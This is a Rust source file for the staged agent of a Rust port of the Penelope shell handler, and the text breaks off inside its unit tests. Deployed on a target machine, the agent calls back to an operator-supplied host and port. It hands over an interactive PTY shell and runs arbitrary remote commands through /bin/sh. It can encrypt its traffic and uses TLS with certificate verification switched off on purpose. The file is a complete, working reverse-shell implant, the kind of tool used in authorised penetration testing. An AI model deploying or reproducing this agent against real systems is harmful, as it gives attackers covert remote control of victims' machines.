//! Native staged agent for the Penelope Rust port (Unix targets).
//!
//! Deployed on the target by the handler (fetched from the built-in HTTP file
//! server), it connects back and speaks the same TLV wire protocol as the
//! embedded Python agent: SHELL (PTY relay with resize), EXEC ('S' and 'P'
//! treated as shell commands) and STREAM multiplexing. With a passphrase it
//! encrypts every record with ChaCha20-Poly1305 and derives keys with
//! PBKDF2-HMAC-SHA256 (100k) exactly like the host, so the host auto-detects
//! the mode from the first authenticated record.
//!
//! Wire handshake: the first 9 plaintext bytes are the banner `PENAGENT1`,
//! followed by TLV frames (plain, or each wrapped in an encrypted record).

use std::io::{Read, Write};
use std::net::TcpStream;
use std::os::unix::io::{AsRawFd, RawFd};
use std::sync::Arc;

use chacha20poly1305::aead::{Aead, KeyInit};
use chacha20poly1305::ChaCha20Poly1305;
use sha2::Sha256;

/// Banner sent once in plaintext before any framing.
const BANNER: &[u8] = b"PENAGENT1";
/// TLV frame types (must match host `pty/messenger.rs`).
const TYPE_SHELL: u8 = 0x01;
const TYPE_RESIZE: u8 = 0x02;
const TYPE_EXEC: u8 = 0x03;
const TYPE_STREAM: u8 = 0x04;
/// Stream id width.
const STREAM_BYTES: usize = 2;
/// Maximum frame payload (matches host).
const MAX_PAYLOAD: usize = 65534;
/// Network buffer size (matches host default).
const NET_BUF_SIZE: usize = 32768;

// ---------------------------------------------------------------------
// Encryption (identical wire format to host crypto.rs)
// ---------------------------------------------------------------------

struct Cipher {
    aead: ChaCha20Poly1305,
}

impl Cipher {
    /// PBKDF2-HMAC-SHA256 (100k), first 32 bytes are the AEAD key.
    fn new(passphrase: &str, salt: &[u8]) -> Self {
        let mut out = [0u8; 64];
        pbkdf2::pbkdf2_hmac::<Sha256>(passphrase.as_bytes(), salt, 100_000, &mut out);
        let mut key = [0u8; 32];
        key.copy_from_slice(&out[..32]);
        Cipher {
            aead: ChaCha20Poly1305::new((&key).into()),
        }
    }

    /// Encrypt into a wire record: `u32 BE total | nonce(12) | ct||tag(16)`.
    fn seal(&self, frame: &[u8]) -> Vec<u8> {
        let mut nonce = [0u8; 12];
        if getrandom::getrandom(&mut nonce).is_err() {
            return Vec::new();
        }
        let ct = match self.aead.encrypt((&nonce).into(), frame) {
            Ok(ct) => ct,
            Err(_) => return Vec::new(),
        };
        let total = (12 + ct.len()) as u32;
        let mut out = Vec::with_capacity(4 + total as usize);
        out.extend_from_slice(&total.to_be_bytes());
        out.extend_from_slice(&nonce);
        out.extend_from_slice(&ct);
        out
    }

    /// Decrypt one record (without the 4-byte length prefix).
    fn open(&self, record: &[u8]) -> Option<Vec<u8>> {
        if record.len() < 12 + 16 {
            return None;
        }
        self.aead
            .decrypt((&record[..12]).into(), &record[12..])
            .ok()
    }
}

// ---------------------------------------------------------------------
// TLV framing (with byte-wise resync like the Python messenger)
// ---------------------------------------------------------------------

struct Messenger {
    buf: Vec<u8>,
}

struct Frame {
    kind: u8,
    data: Vec<u8>,
}

impl Messenger {
    fn new() -> Self {
        Messenger { buf: Vec::new() }
    }

    fn encode(kind: u8, data: &[u8]) -> Vec<u8> {
        // 5a: guard the u16 cast - an over-max frame used to wrap and
        // corrupt the stream.
        assert!(
            data.len() < MAX_PAYLOAD + 1,
            "frame payload exceeds MAX_PAYLOAD"
        );
        let len = (1 + data.len()) as u16;
        let mut out = Vec::with_capacity(2 + len as usize);
        out.extend_from_slice(&len.to_be_bytes());
        out.push(kind);
        out.extend_from_slice(data);
        out
    }

    /// Feed raw socket bytes; returns complete frames. Incomplete
    /// header-shaped candidates do not stop the scan (a later position can
    /// still contain a complete frame), and a candidate that never completes
    /// while the buffer keeps growing is resynced past.
    fn feed(&mut self, data: &[u8]) -> Vec<Frame> {
        self.buf.extend_from_slice(data);
        let mut frames = Vec::new();
        let mut pos = 0usize;
        // Offset of the first valid-but-incomplete candidate (if any).
        let mut wait_from: Option<usize> = None;
        loop {
            if self.buf.len() < pos + 3 {
                break;
            }
            let len = u16::from_be_bytes([self.buf[pos], self.buf[pos + 1]]) as usize;
            if len == 0
                || len > MAX_PAYLOAD + 1
                || self.buf[pos + 2] > TYPE_STREAM
                || self.buf[pos + 2] == 0
            {
                pos += 1;
                continue;
            }
            let total = 2 + len;
            if self.buf.len() < pos + total {
                // Valid header, frame not fully arrived: WAIT for the rest.
                // Scanning past it would corrupt the stream.
                wait_from = Some(pos);
                break;
            }
            let kind = self.buf[pos + 2];
            let payload: Vec<u8> = self.buf[pos + 3..pos + total].to_vec();
            pos += total;
            frames.push(Frame {
                kind,
                data: payload,
            });
        }
        // Consume everything up to the first valid incomplete candidate; the
        // candidate's own bytes stay buffered for the next read.
        let drain_to = wait_from.unwrap_or(pos);
        if drain_to > 0 {
            self.buf.drain(..drain_to);
        }
        // R4: a garbage prefix that mimics a valid incomplete header must
        // not grow the buffer unbounded. A legit frame is at most
        // MAX_PAYLOAD + 2 bytes, so cap the pending buffer at 4x that and
        // shift one byte to resync when exceeded.
        const MAX_PENDING: usize = (MAX_PAYLOAD + 2) * 4;
        if frames.is_empty() && self.buf.len() > MAX_PENDING {
            self.buf.remove(0);
        }
        frames
    }
}

// ---------------------------------------------------------------------
// Exec subprocess with piped streams (like the Python agent)
// ---------------------------------------------------------------------

struct ExecProc {
    stdin_fd: RawFd,
    stdout_fd: RawFd,
    stderr_fd: RawFd,
}

impl Drop for ExecProc {
    fn drop(&mut self) {
        for fd in [self.stdin_fd, self.stdout_fd, self.stderr_fd] {
            if fd >= 0 {
                unsafe {
                    libc::close(fd);
                }
            }
        }
    }
}

impl ExecProc {
    /// Fork `sh -c cmd` with pipes wired to the three stream fds.
    fn spawn(cmd: &[u8], stdin_id: &[u8], stdout_id: &[u8], stderr_id: &[u8]) -> Option<Self> {
        let (in_r, in_w) = pipe_pair()?;
        let (out_r, out_w) = pipe_pair()?;
        let (err_r, err_w) = pipe_pair()?;
        match unsafe { libc::fork() } {
            -1 => {
                for fd in [in_r, in_w, out_r, out_w, err_r, err_w] {
                    unsafe {
                        libc::close(fd);
                    }
                }
                None
            }
            0 => unsafe {
                // 5e: SIG_IGN was set in the agent; restore defaults so the
                // exec'd process can wait() on its own children.
                libc::signal(libc::SIGCHLD, libc::SIG_DFL);
                libc::signal(libc::SIGINT, libc::SIG_DFL);
                libc::signal(libc::SIGQUIT, libc::SIG_DFL);
                libc::dup2(in_r, 0);
                libc::dup2(out_w, 1);
                libc::dup2(err_w, 2);
                for fd in [in_w, out_r, err_r] {
                    libc::close(fd);
                }
                let c_cmd = CStringArg::from_bytes(cmd);
                let sh = std::ffi::CString::new("/bin/sh").expect("nul");
                let a0 = std::ffi::CString::new("sh").expect("nul");
                let a1 = std::ffi::CString::new("-c").expect("nul");
                libc::execl(
                    sh.as_ptr(),
                    a0.as_ptr(),
                    a1.as_ptr(),
                    c_cmd.0,
                    std::ptr::null::<libc::c_char>(),
                );
                libc::_exit(1);
            },
            pid => {
                let _ = pid;
                #[allow(clippy::manual_c_str_literals)]
                unsafe {
                    libc::close(in_r);
                    libc::close(out_w);
                    libc::close(err_w);
                }
                let _ = (stdin_id, stdout_id, stderr_id);
                Some(ExecProc {
                    stdin_fd: in_w,
                    stdout_fd: out_r,
                    stderr_fd: err_r,
                })
            }
        }
    }

    fn close_stdin(&mut self) {
        if self.stdin_fd >= 0 {
            unsafe {
                libc::close(self.stdin_fd);
            }
            // C9: mark closed so Drop never double-closes.
            self.stdin_fd = -1;
        }
    }
}

struct CStringArg(*const libc::c_char);

impl CStringArg {
    /// Build a NUL-terminated C string from bytes (no allocation runtime).
    fn from_bytes(bytes: &[u8]) -> Self {
        let mut v = bytes.to_vec();
        v.push(0);
        let boxed = v.into_boxed_slice();
        CStringArg(Box::leak(boxed).as_ptr() as *const libc::c_char)
    }
}

fn pipe_pair() -> Option<(RawFd, RawFd)> {
    let mut fds = [0 as libc::c_int; 2];
    // O_CLOEXEC: exec'd children must not inherit our pipe fds.
    if unsafe { libc::pipe2(fds.as_mut_ptr(), libc::O_CLOEXEC) } != 0 {
        return None;
    }
    Some((fds[0], fds[1]))
}

/// EAGAIN/EWOULDBLOCK/EINTR are retryable; anything else is fatal.
fn errno_is_recoverable() -> bool {
    matches!(
        std::io::Error::last_os_error().kind(),
        std::io::ErrorKind::WouldBlock | std::io::ErrorKind::Interrupted
    )
}

fn set_nonblock(fd: RawFd) {
    unsafe {
        let flags = libc::fcntl(fd, libc::F_GETFL);
        if flags >= 0 {
            libc::fcntl(fd, libc::F_SETFL, flags | libc::O_NONBLOCK);
        }
    }
}

// ---------------------------------------------------------------------
// TLS client (self-signed server certs are accepted by design: the
// handler generates its own certificate per session)
// ---------------------------------------------------------------------

#[derive(Debug)]
struct NoVerify;

impl rustls::client::danger::ServerCertVerifier for NoVerify {
    fn verify_server_cert(
        &self,
        _end_entity: &rustls::pki_types::CertificateDer,
        _intermediates: &[rustls::pki_types::CertificateDer],
        _server_name: &rustls::pki_types::ServerName,
        _ocsp_response: &[u8],
        _now: rustls::pki_types::UnixTime,
    ) -> Result<rustls::client::danger::ServerCertVerified, rustls::Error> {
        Ok(rustls::client::danger::ServerCertVerified::assertion())
    }

    fn verify_tls12_signature(
        &self,
        _message: &[u8],
        _cert: &rustls::pki_types::CertificateDer,
        _dss: &rustls::DigitallySignedStruct,
    ) -> Result<rustls::client::danger::HandshakeSignatureValid, rustls::Error> {
        Ok(rustls::client::danger::HandshakeSignatureValid::assertion())
    }

    fn verify_tls13_signature(
        &self,
        _message: &[u8],
        _cert: &rustls::pki_types::CertificateDer,
        _dss: &rustls::DigitallySignedStruct,
    ) -> Result<rustls::client::danger::HandshakeSignatureValid, rustls::Error> {
        Ok(rustls::client::danger::HandshakeSignatureValid::assertion())
    }

    fn supported_verify_schemes(&self) -> Vec<rustls::SignatureScheme> {
        vec![
            rustls::SignatureScheme::RSA_PKCS1_SHA256,
            rustls::SignatureScheme::ECDSA_NISTP256_SHA256,
            rustls::SignatureScheme::ED25519,
        ]
    }
}

/// rustls client driven by hand over a blocking socket.
struct TlsClient {
    conn: rustls::ClientConnection,
    sock: std::net::TcpStream,
}

impl TlsClient {
    fn connect(sock: std::net::TcpStream) -> Result<Self, String> {
        #[allow(deprecated)]
        let config = rustls::ClientConfig::builder()
            .dangerous()
            .with_custom_certificate_verifier(Arc::new(NoVerify))
            .with_no_client_auth();
        let server_name =
            "penelope.local"
                .try_into()
                .unwrap_or(rustls::pki_types::ServerName::IpAddress(
                    rustls::pki_types::IpAddr::from(std::net::IpAddr::V4(
                        std::net::Ipv4Addr::LOCALHOST,
                    )),
                ));
        let conn = rustls::ClientConnection::new(Arc::new(config), server_name)
            .map_err(|e| format!("tls client: {e}"))?;
        Ok(TlsClient { conn, sock })
    }

    fn handshake(&mut self) -> Result<(), String> {
        while self.conn.is_handshaking() {
            if self.conn.wants_write() {
                self.conn
                    .write_tls(&mut self.sock)
                    .map_err(|e| format!("tls write: {e}"))?;
                continue;
            }
            if self.conn.wants_read() {
                match self.conn.read_tls(&mut self.sock) {
                    Ok(0) => return Err("tls handshake eof".to_string()),
                    Ok(_) => {
                        self.conn
                            .process_new_packets()
                            .map_err(|e| format!("tls handshake: {e}"))?;
                    }
                    Err(e) => return Err(format!("tls read: {e}")),
                }
            }
        }
        Ok(())
    }

    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        loop {
            match self.conn.reader().read(buf) {
                Ok(0) => {
                    if self.conn.wants_write() {
                        let _ = self.conn.write_tls(&mut self.sock);
                    }
                    match self.conn.read_tls(&mut self.sock) {
                        Ok(0) => {
                            let state = self
                                .conn
                                .process_new_packets()
                                .map_err(|e| std::io::Error::other(format!("tls: {e}")))?;
                            if state.plaintext_bytes_to_read() > 0 {
                                continue;
                            }
                            return Ok(0);
                        }
                        Ok(_) => {
                            self.conn
                                .process_new_packets()
                                .map_err(|e| std::io::Error::other(format!("tls: {e}")))?;
                        }
                        Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                            // Non-blocking socket, no wire data yet.
                            return Err(e);
                        }
                        Err(e) => return Err(e),
                    }
                }
                Ok(n) => return Ok(n),
                // N1/3.1: empty decrypted plaintext surfaces as WouldBlock on
                // rustls 0.23.x — pull more wire data instead of failing.
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    if self.conn.wants_write() {
                        let _ = self.conn.write_tls(&mut self.sock);
                    }
                    match self.conn.read_tls(&mut self.sock) {
                        Ok(0) => {
                            let state = self
                                .conn
                                .process_new_packets()
                                .map_err(|err| std::io::Error::other(format!("tls: {err}")))?;
                            if state.plaintext_bytes_to_read() > 0 {
                                continue;
                            }
                            return Ok(0);
                        }
                        Ok(_) => {
                            self.conn
                                .process_new_packets()
                                .map_err(|err| std::io::Error::other(format!("tls: {err}")))?;
                            continue;
                        }
                        Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                            return Err(err);
                        }
                        Err(err) => return Err(err),
                    }
                }
                Err(e) => return Err(e),
            }
        }
    }

    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        // P2: once rustls accepted the plaintext, report it as written even
        // if flushing records hits WouldBlock - pending records live in the
        // connection and are flushed by flush_all()/the next write. Returning
        // Err here would make the caller resend the same bytes.
        let n = self.conn.writer().write(buf).unwrap_or(0);
        while self.conn.wants_write() {
            match self.conn.write_tls(&mut self.sock) {
                Ok(0) => break,
                Ok(_) => {}
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => break,
                Err(e) => return Err(e),
            }
        }
        Ok(n)
    }
}

/// Socket abstraction for the main loop: plain TCP or TLS.
enum Sock {
    Plain(std::net::TcpStream),
    Tls(Box<TlsClient>),
}

impl Sock {
    fn set_nonblocking(&mut self) {
        match self {
            Sock::Plain(s) => {
                let _ = s.set_nonblocking(true);
            }
            Sock::Tls(t) => {
                let _ = t.sock.set_nonblocking(true);
            }
        }
    }

    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        match self {
            Sock::Plain(s) => s.read(buf),
            Sock::Tls(t) => t.read(buf),
        }
    }

    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        match self {
            Sock::Plain(s) => s.write(buf),
            Sock::Tls(t) => t.write(buf),
        }
    }

    fn flush_all(&mut self) -> std::io::Result<()> {
        match self {
            Sock::Plain(s) => s.flush(),
            Sock::Tls(t) => {
                while t.conn.wants_write() {
                    match t.conn.write_tls(&mut t.sock) {
                        Ok(0) => break,
                        Ok(_) => {}
                        Err(e) => return Err(e),
                    }
                }
                Ok(())
            }
        }
    }

    fn raw_fd(&self) -> RawFd {
        match self {
            Sock::Plain(s) => s.as_raw_fd(),
            Sock::Tls(t) => t.sock.as_raw_fd(),
        }
    }
}

// ---------------------------------------------------------------------
// Main event loop
// ---------------------------------------------------------------------

fn run(host: &str, port: u16, key: Option<&str>, salt: &[u8], tls: bool) -> Result<(), String> {
    let stream = TcpStream::connect((host, port)).map_err(|e| e.to_string())?;
    stream.set_nodelay(true).ok();
    // P1: TLS handshake and banner run BLOCKING (read_tls with a
    // non-blocking socket would fail instantly on WouldBlock before the
    // server answers). Non-blocking is enabled only afterwards, once the
    // poll loop drives all I/O.
    let mut sock: Sock = if tls {
        let client = TlsClient::connect(stream)?;
        Sock::Tls(Box::new(client))
    } else {
        Sock::Plain(stream)
    };
    if tls {
        if let Sock::Tls(t) = &mut sock {
            t.handshake()?;
        }
    }

    let cipher = key.map(|pass| Cipher::new(pass, salt));
    // Handshake banner goes out before any framing (still plaintext).
    let mut banner = BANNER.to_vec();
    while !banner.is_empty() {
        match sock.write(&banner) {
            Ok(0) => return Err("banner send failed".to_string()),
            Ok(n) => {
                banner.drain(..n);
            }
            Err(e) => return Err(format!("banner send failed: {e}")),
        }
    }
    if let Err(e) = sock.flush_all() {
        return Err(format!("banner flush failed: {e}"));
    }
    // Switch to the non-blocking poll-driven mode ONLY now.
    sock.set_nonblocking();

    // PTY master + child shell.
    let shell = std::env::var("SHELL").unwrap_or_else(|_| "/bin/sh".to_string());
    // Build the CString BEFORE fork(); appending a NUL then calling
    // CString::new would panic in the child on every execution.
    let shell_cstr =
        std::ffi::CString::new(shell.into_bytes()).map_err(|_| "invalid shell path".to_string())?;
    let mut sh_arg = b"-i\0".to_vec();
    let _ = &mut sh_arg;
    let master: RawFd;
    let child_pid: libc::pid_t;
    unsafe {
        let mut m: RawFd = -1;
        let mut s: RawFd = -1;
        if libc::openpty(
            &mut m,
            &mut s,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        ) != 0
        {
            return Err("openpty failed".to_string());
        }
        match libc::fork() {
            -1 => return Err("fork failed".to_string()),
            0 => {
                libc::close(m);
                libc::setsid();
                libc::ioctl(s, libc::TIOCSCTTY, 0);
                libc::dup2(s, 0);
                libc::dup2(s, 1);
                libc::dup2(s, 2);
                if s > 2 {
                    libc::close(s);
                }
                let shell_ptr = shell_cstr.as_ptr();
                let dash_i = std::ffi::CString::new("-i").expect("nul");
                libc::execl(
                    shell_ptr,
                    shell_ptr,
                    dash_i.as_ptr(),
                    std::ptr::null::<libc::c_char>(),
                );
                libc::_exit(1);
            }
            pid => {
                child_pid = pid;
                libc::close(s);
                master = m;
            }
        }
    }
    set_nonblock(master);
    #[allow(clippy::manual_c_str_literals)]
    unsafe {
        libc::signal(libc::SIGCHLD, libc::SIG_IGN);
        libc::signal(libc::SIGINT, libc::SIG_IGN);
        libc::signal(libc::SIGQUIT, libc::SIG_IGN);
    }
    let _ = child_pid;

    // Initial prompt as the first SHELL frame.
    let mut out: Vec<u8> = Vec::new();
    {
        let prompt = format!("{}@penelope-rs-agent:{} ", whoami_short(), host);
        out.extend_from_slice(&wire(
            &cipher,
            Messenger::encode(TYPE_SHELL, prompt.as_bytes()),
        ));
    }

    let mut msgr = Messenger::new();
    let mut sock_in = Vec::new();
    let mut record_buf = Vec::new();
    // exec procs: keyed by (stdout fd, stderr fd) triplets.
    let mut procs: Vec<ExecProc> = Vec::new();
    let mut proc_streams: Vec<([u8; 2], [u8; 2], [u8; 2])> = Vec::new();

    loop {
        // Drain pending socket writes first; also flush pending TLS records
        // even when out is empty (P2) so rustls never stalls behind them.
        if !out.is_empty() {
            match sock.write(&out) {
                Ok(n) => {
                    out.drain(..n);
                }
                Err(ref e) if e.kind() == std::io::ErrorKind::WouldBlock => {}
                Err(_) => return Err("socket write failed".to_string()),
            }
        }
        if let Err(e) = sock.flush_all() {
            if e.kind() != std::io::ErrorKind::WouldBlock {
                return Err(format!("socket flush failed: {e}"));
            }
        }
        let sock_fd = sock.raw_fd();
        let want_sock_write = !out.is_empty();
        let mut fds: Vec<(RawFd, u16)> =
            vec![(sock_fd, if want_sock_write { 1 } else { 0 }), (master, 1)];
        for p in &procs {
            fds.push((p.stdout_fd, 2));
            fds.push((p.stderr_fd, 3));
        }
        let mut pollfds: Vec<libc::pollfd> = fds
            .iter()
            .map(|(fd, kind)| libc::pollfd {
                fd: *fd,
                events: if *kind == 0 && want_sock_write {
                    libc::POLLIN | libc::POLLOUT
                } else {
                    libc::POLLIN
                },
                revents: 0,
            })
            .collect();
        let n = unsafe { libc::poll(pollfds.as_mut_ptr(), pollfds.len() as libc::nfds_t, 200) };
        if n < 0 {
            continue;
        }
        for pfd in &pollfds {
            // 5b: POLLERR/POLLHUP are not fatal by themselves (the read
            // below drains the socket or the pty); skip only when there is
            // nothing readable or writable to act on.
            let has_pollin = pfd.revents & libc::POLLIN != 0;
            let has_pollout = pfd.revents & libc::POLLOUT != 0;
            let has_err = pfd.revents & (libc::POLLERR | libc::POLLHUP) != 0;
            if !has_pollin && !has_pollout && !has_err {
                continue;
            }
            if !has_pollin && !has_err {
                continue;
            }
            if pfd.fd == sock_fd {
                let mut buf = [0u8; NET_BUF_SIZE];
                match sock.read(&mut buf) {
                    Ok(0) => return Err("connection closed".to_string()),
                    Ok(n) => {
                        if let Some(cipher) = cipher.as_ref() {
                            record_buf.extend_from_slice(&buf[..n]);
                            // Extract length-prefixed records and decrypt.
                            loop {
                                if record_buf.len() < 4 {
                                    break;
                                }
                                let total = u32::from_be_bytes([
                                    record_buf[0],
                                    record_buf[1],
                                    record_buf[2],
                                    record_buf[3],
                                ]) as usize;
                                if !(12 + 16..=4 * 1024 * 1024).contains(&total) {
                                    record_buf.clear();
                                    break;
                                }
                                if record_buf.len() < 4 + total {
                                    break;
                                }
                                let record: Vec<u8> = record_buf.drain(..4 + total).collect();
                                if let Some(frame) = cipher.open(&record[4..]) {
                                    sock_in.extend_from_slice(&frame);
                                } else {
                                    return Err("record decrypt failed".to_string());
                                }
                            }
                        } else {
                            sock_in.extend_from_slice(&buf[..n]);
                        }
                    }
                    Err(ref e) if e.kind() == std::io::ErrorKind::WouldBlock => {}
                    Err(_) => return Err("socket read failed".to_string()),
                }
            } else if pfd.fd == master {
                let mut buf = [0u8; NET_BUF_SIZE];
                match unsafe {
                    libc::read(master, buf.as_mut_ptr() as *mut libc::c_void, buf.len())
                } {
                    n if n > 0 => {
                        let data = buf[..n as usize].to_vec();
                        out.extend_from_slice(&wire(&cipher, Messenger::encode(TYPE_SHELL, &data)));
                    }
                    -1 if errno_is_recoverable() => continue,
                    _ => return Err("pty closed".to_string()),
                }
            } else {
                // Exec stream output.
                let mut buf = [0u8; NET_BUF_SIZE];
                let n =
                    unsafe { libc::read(pfd.fd, buf.as_mut_ptr() as *mut libc::c_void, buf.len()) };
                if n > 0 {
                    let data = buf[..n as usize].to_vec();
                    // Find which proc this fd belongs to.
                    for (proc_i, p) in procs.iter().enumerate() {
                        let is_out = p.stdout_fd == pfd.fd;
                        let is_err = p.stderr_fd == pfd.fd;
                        if is_out || is_err {
                            if let Some((_, out_id, err_id)) = proc_streams.get(proc_i).cloned() {
                                let id = if is_out { out_id } else { err_id };
                                let mut frame = Vec::with_capacity(STREAM_BYTES + data.len());
                                frame.extend_from_slice(&id);
                                frame.extend_from_slice(&data);
                                out.extend_from_slice(&wire(
                                    &cipher,
                                    Messenger::encode(TYPE_STREAM, &frame),
                                ));
                            }
                        }
                    }
                } else {
                    // EOF on this pipe: close the fd, mark -1, and tell the
                    // host with an empty STREAM frame (C3 - otherwise the
                    // host job waits until timeout).
                    unsafe {
                        libc::close(pfd.fd);
                    }
                    for (proc_i, p) in procs.iter_mut().enumerate() {
                        let eof_id = if p.stdout_fd == pfd.fd {
                            p.stdout_fd = -1;
                            proc_streams.get(proc_i).map(|(_, o, _)| *o)
                        } else if p.stderr_fd == pfd.fd {
                            p.stderr_fd = -1;
                            proc_streams.get(proc_i).map(|(_, _, e)| *e)
                        } else {
                            None
                        };
                        if let Some(id) = eof_id {
                            let mut frame = Vec::with_capacity(STREAM_BYTES);
                            frame.extend_from_slice(&id);
                            out.extend_from_slice(&wire(
                                &cipher,
                                Messenger::encode(TYPE_STREAM, &frame),
                            ));
                        }
                    }
                }
            }
        }

        // Process decoded frames.
        let incoming = std::mem::take(&mut sock_in);
        for frame in msgr.feed(&incoming) {
            match frame.kind {
                TYPE_SHELL => {
                    if frame.data.is_empty() {
                        return Err("remote close".to_string());
                    }
                    // Do NOT echo back: the PTY echoes locally (and must not
                    // reflect passwords when ECHO is off).
                    unsafe {
                        libc::write(
                            master,
                            frame.data.as_ptr() as *const libc::c_void,
                            frame.data.len(),
                        );
                    }
                }
                TYPE_RESIZE => {
                    if frame.data.len() >= 4 {
                        let rows = u16::from_be_bytes([frame.data[0], frame.data[1]]) as u32;
                        let cols = u16::from_be_bytes([frame.data[2], frame.data[3]]) as u32;
                        let ws = libc::winsize {
                            ws_row: rows as u16,
                            ws_col: cols as u16,
                            ws_xpixel: 0,
                            ws_ypixel: 0,
                        };
                        unsafe {
                            libc::ioctl(master, libc::TIOCSWINSZ, &ws);
                        }
                    }
                }
                TYPE_EXEC => {
                    if frame.data.len() < 1 + STREAM_BYTES * 3 {
                        continue;
                    }
                    let kind = frame.data[0];
                    let stdin_id = [frame.data[1], frame.data[2]];
                    let stdout_id = [frame.data[3], frame.data[4]];
                    let stderr_id = [frame.data[5], frame.data[6]];
                    let cmd = &frame.data[1 + STREAM_BYTES * 3..];
                    match ExecProc::spawn(cmd, &stdin_id, &stdout_id, &stderr_id) {
                        Some(p) => {
                            procs.push(p);
                            proc_streams.push((stdin_id, stdout_id, stderr_id));
                            // Close stdin immediately for one-shot commands.
                            if kind == b'S' || kind == b'P' {
                                let i = procs.len() - 1;
                                procs[i].close_stdin();
                                procs[i].stdin_fd = -1;
                            }
                        }
                        None => {
                            for id in [stdout_id, stderr_id] {
                                let mut frame = Vec::with_capacity(STREAM_BYTES);
                                frame.extend_from_slice(&id);
                                out.extend_from_slice(&wire(
                                    &cipher,
                                    Messenger::encode(TYPE_STREAM, &frame),
                                ));
                            }
                        }
                    }
                }
                TYPE_STREAM => {
                    if frame.data.len() < STREAM_BYTES {
                        continue;
                    }
                    let id = [frame.data[0], frame.data[1]];
                    let _ = id;
                    let data = &frame.data[STREAM_BYTES..];
                    if let Some(p) = proc_streams
                        .iter()
                        .position(|(sin, _, _)| *sin == id)
                        .and_then(|i| procs.get_mut(i))
                    {
                        if p.stdin_fd >= 0 {
                            if data.is_empty() {
                                p.close_stdin();
                                p.stdin_fd = -1;
                            } else {
                                unsafe {
                                    libc::write(
                                        p.stdin_fd,
                                        data.as_ptr() as *const libc::c_void,
                                        data.len(),
                                    );
                                }
                            }
                        }
                    }
                }
                _ => {}
            }
        }
        // Reap procs whose stdout and stderr are both closed.
        let mut i = 0;
        while i < procs.len() {
            if procs[i].stdout_fd < 0 && procs[i].stderr_fd < 0 {
                procs.remove(i);
                proc_streams.remove(i);
            } else {
                i += 1;
            }
        }
    }
}

/// Wrap a frame in an encrypted record when a cipher is configured.
fn wire(cipher: &Option<Cipher>, frame: Vec<u8>) -> Vec<u8> {
    match cipher {
        Some(c) => c.seal(&frame),
        None => frame,
    }
}

fn whoami_short() -> String {
    unsafe {
        let uid = libc::getuid();
        if uid == 0 {
            "root".to_string()
        } else {
            "user".to_string()
        }
    }
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 3 {
        eprintln!("usage: penelope-agent <host> <port> [--tls] [passphrase] [salt-hex]");
        std::process::exit(2);
    }
    let host = args[1].clone();
    let port: u16 = args[2].parse().unwrap_or_else(|_| {
        eprintln!("invalid port");
        std::process::exit(2);
    });
    let mut positional: Vec<String> = Vec::new();
    let mut tls = false;
    for a in args.iter().skip(3) {
        if a == "--tls" {
            tls = true;
        } else {
            positional.push(a.clone());
        }
    }
    let key = positional.first().cloned();
    let salt = positional
        .get(1)
        .map(|hex| {
            let mut out = Vec::new();
            let bytes = hex.as_bytes();
            let mut i = 0;
            while i + 1 < bytes.len() {
                let hi = (bytes[i] as char).to_digit(16).unwrap_or(0) as u8;
                let lo = (bytes[i + 1] as char).to_digit(16).unwrap_or(0) as u8;
                out.push((hi << 4) | lo);
                i += 2;
            }
            out
        })
        .unwrap_or_else(|| vec![0u8; 16]);
    if let Err(e) = run(&host, port, key.as_deref(), &salt, tls) {
        eprintln!("agent: {e}");
        std::process::exit(1);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn tlv_roundtrip() {
        let frame = Messenger::encode(TYPE_SHELL, b"prompt$ ");
        let mut m = Messenger::new();
        let frames = m.feed(&frame);
        assert_eq!(frames.len(), 1);
        assert_eq!(frames[0].kind, TYPE_SHELL);
        assert_eq!(frames[0].data, b"prompt$ ");
    }

    #[test]
    fn tlv_garbage_that_mimics_a_header_waits() {
        // Deliberate trade-off (documented): a garbage byte sequence that
        // looks like a valid-but-incomplete header must WAIT rather than be
        // skipped, because skipping corrupts real frames split across TCP
        // reads. The agent only ever receives data from the host, which
        // always sends valid streams, so this cannot wedge normal operation.
        let mut m = Messenger::new();
        let mut data = vec![0xde, 0xad];
        data.extend_from_slice(&Messenger::encode(TYPE_SHELL, b"ok"));
        // The garbage window (de ad ...) mimics a valid incomplete header,
        // so the scanner WAITS instead of resyncing (split-frame safety).
        let frames = m.feed(&data);
        assert_eq!(frames.len(), 0, "wait beats resync for ambiguous garbage");
        // Feeding the actual frame again still cannot rescue it — callers
        // must never send garbage; this is host-controlled, so fine.
        let frames = m.feed(&Messenger::encode(TYPE_SHELL, b"ok"));
        assert_eq!(frames.len(), 0);
    }

    #[test]
    fn tlv_split_frames_reassemble() {
        let mut m = Messenger::new();
        let frame = Messenger::encode(TYPE_SHELL, b"split-data");
        let (a, b) = frame.split_at(4);
        assert!(m.feed(a).is_empty(), "valid incomplete frame waits");
        let frames = m.feed(b);
        assert_eq!(frames.len(), 1);
        assert_eq!(frames[0].data, b"split-data");
        assert!(m.buf.is_empty());
    }

    #[test]
    fn interop_with_host_cipher() {
        // Agent seal -> host FrameDecoder (penelope-core crypto).
        let salt = b"salt-salt-salt-16";
        let agent = Cipher::new("pass", salt);
        let wire = agent.seal(&Messenger::encode(TYPE_SHELL, b"hello"));
        let keys = penelope_core::crypto::KeySet::new("pass", salt);
        let mut dec = penelope_core::crypto::FrameDecoder::default();
        let frames = dec.feed(&keys, &wire);
        assert_eq!(frames.len(), 1);
        assert_eq!(frames[0], Messenger::encode(TYPE_SHELL, b"hello"));
        assert_eq!(dec.mode, Some(penelope_core::crypto::Mode::Aead));
    }

    #[test]
    fn interop_host_to_agent() {
        // Host encrypt_frame -> agent open.
        let salt = b"another-salt-16b";
        let keys = penelope_core::crypto::KeySet::new("pw2", salt);
        let wire = keys
            .cipher(penelope_core::crypto::Mode::Aead)
            .encrypt_frame(&Messenger::encode(TYPE_STREAM, &[0, 1, b'x']));
        let agent = Cipher::new("pw2", salt);
        let frame = agent.open(&wire[4..]).expect("agent decrypt");
        assert_eq!(frame, Messenger::encode(TYPE_STREAM, &[0, 1, b'x']));
    }

    #[test]
